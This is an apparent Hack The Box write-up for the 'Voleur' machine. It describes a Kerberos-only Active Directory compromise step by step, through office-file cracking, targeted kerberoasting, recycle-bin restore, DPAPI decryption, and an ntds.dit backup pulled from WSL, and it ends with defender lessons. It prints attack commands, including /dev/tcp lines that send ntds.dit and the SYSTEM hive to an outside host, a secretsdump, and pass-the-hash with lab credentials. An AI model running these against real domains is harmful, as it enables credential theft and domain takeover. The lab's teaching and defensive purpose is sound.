---
aliases: ["/writeups/htb-voleur/"]
title: "HTB — Voleur"
date: 2026-11-23
side: "red"
summary: "A Kerberos-only domain: a password-protected spreadsheet cracks to a service account, a targeted kerberoast reaches WinRM, a deleted user is restored from the AD recycle bin and its DPAPI blobs decrypted, and a WSL backup of ntds.dit yields the Administrator hash."
tags: ["htb-machine", "active-directory", "kerberos", "dpapi", "ntds", "recycle-bin", "wsl"]
---
**Box:** Voleur &nbsp;·&nbsp; **OS:** Windows (AD / `voleur.htb`) &nbsp;·&nbsp; **Difficulty:** Medium &nbsp;·&nbsp; **IP:** 10.10.11.76

{{< figure src="solved.png" alt="HTB solved badge for Voleur" class="solved-badge" >}}

Voleur is a long, authentic AD chain with a twist: NTLM is disabled, so everything runs over **Kerberos** (ticket in, ticket out). It walks through a cracked office document, a targeted kerberoast, an **AD recycle-bin restore**, **DPAPI** credential decryption, and finally a backup of `ntds.dit` exfiltrated from a **WSL** install on the DC.

## Foothold

Starting creds are `ryan.naylor : HollowOct31Nyt`. Because NTLM is off, request a TGT first and work with `-k`:

```bash
sudo ntpdate voleur.htb
impacket-getTGT voleur.htb/'ryan.naylor':'HollowOct31Nyt'
export KRB5CCNAME=$(pwd)/ryan.naylor.ccache
```

The `IT` share holds a password-protected `Access_Review.xlsx`. Crack it offline and open it:

```bash
office2john Access_Review.xlsx > hash.txt
john --wordlist=rockyou.txt hash.txt          # football1
msoffcrypto-tool Access_Review.xlsx decrypted.xlsx -p football1
```

{{< figure src="01-access-review.png" alt="The decrypted Access_Review.xlsx showing service account credentials" caption="The decrypted spreadsheet leaks svc_ldap's password." >}}

It contains `svc_ldap : M1XyC9pW7qT5Vn`. A **targeted kerberoast** as `svc_ldap` recovers a crackable ticket for `svc_winrm`:

```bash
python3 targetedKerberoast.py -k --dc-host dc.voleur.htb -u svc_ldap -d voleur.htb
john --wordlist=rockyou.txt winrhash.txt      # AFireInsidedeOzarctica980219afi
impacket-getTGT voleur.htb/'svc_winrm':'AFireInsidedeOzarctica980219afi'
evil-winrm -i dc.voleur.htb -k svc_winrm.ccache -r voleur.htb   # user.txt
```

## Root path — recycle bin → DPAPI → WSL backup

{{< figure src="02-restore-clue.png" alt="Clue pointing to a deleted user needing restoration" caption="svc_ldap can restore deleted objects — the path runs through a recycled user." >}}

`svc_ldap` can restore deleted AD objects. Running a process as `svc_ldap` (via RunasCs) and querying the recycle bin reveals a deleted user, **Todd Wolfe**; restore it:

```powershell
Get-ADObject -Filter 'isDeleted -eq $true -and objectClass -eq "user"' -IncludeDeletedObjects
Get-ADObject -Filter 'Name -like "*Todd Wolfe*"' -IncludeDeletedObjects | Restore-ADObject
```

Todd's archived profile (on the `IT` share) contains his **DPAPI** masterkey and a stored credential blob. With his password, decrypt the masterkey, then the credential — which yields `jeremy.combs`:

```bash
impacket-dpapi masterkey -file <mk> -sid S-1-5-21-...-1110 -password NightT1meP1dg3on14
impacket-dpapi credential -file <cred> -key 0x...
# Username : jeremy.combs   Unknown : qT3V9pLXyN7W4m
```

`jeremy.combs` can read `IT\Third-Line Support`, which holds an `id_rsa` for **svc_backup** and a note: *"I've part configured WSL to see if we can utilize any of the backup tools from Linux."* So the DC runs an OpenSSH/WSL instance on port 2222. SSH in as `svc_backup` and exfiltrate the backup copies of `ntds.dit` and the `SYSTEM` hive:

```bash
ssh -i id_rsa svc_backup@voleur.htb -p 2222
# in WSL, under /mnt/c/IT/Third-Line Support/Backups/
cat 'Active Directory/ntds.dit' > /dev/tcp/10.10.14.3/3333
cat registry/SYSTEM        > /dev/tcp/10.10.14.3/3333
```

Dump the domain hashes offline and Kerberos-authenticate as Administrator:

```bash
impacket-secretsdump -ntds ntds.dit -system SYSTEM local
impacket-getTGT voleur.htb/'Administrator' -hashes :e656e07c56d831611b577b160b259ad2
evil-winrm -i dc.voleur.htb -k Administrator.ccache -r voleur.htb   # root.txt
```

## What a defender should have caught

- **A password-protected spreadsheet as "access control."** Office encryption with a rockyou-weak password is not protection — and it held real service-account credentials. Keep credentials out of documents entirely.
- **A service account that can restore deleted objects.** Recycle-bin restore rights let `svc_ldap` resurrect a user whose secrets were still recoverable. Scope `Reanimate-Tombstones`/restore rights tightly, and purge archived profiles that contain DPAPI material.
- **DPAPI blobs left in an archived profile on a share.** A user's masterkey plus credential blob plus their password equals plaintext stored credentials. Don't retain user profile data on reachable shares.
- **Unprotected AD backups (and WSL on a DC).** A readable `ntds.dit`/`SYSTEM` backup is domain-wide compromise, and a side-loaded WSL/SSH service widens the attack surface of the DC itself. Encrypt and access-restrict backups, and keep extra runtimes off domain controllers.
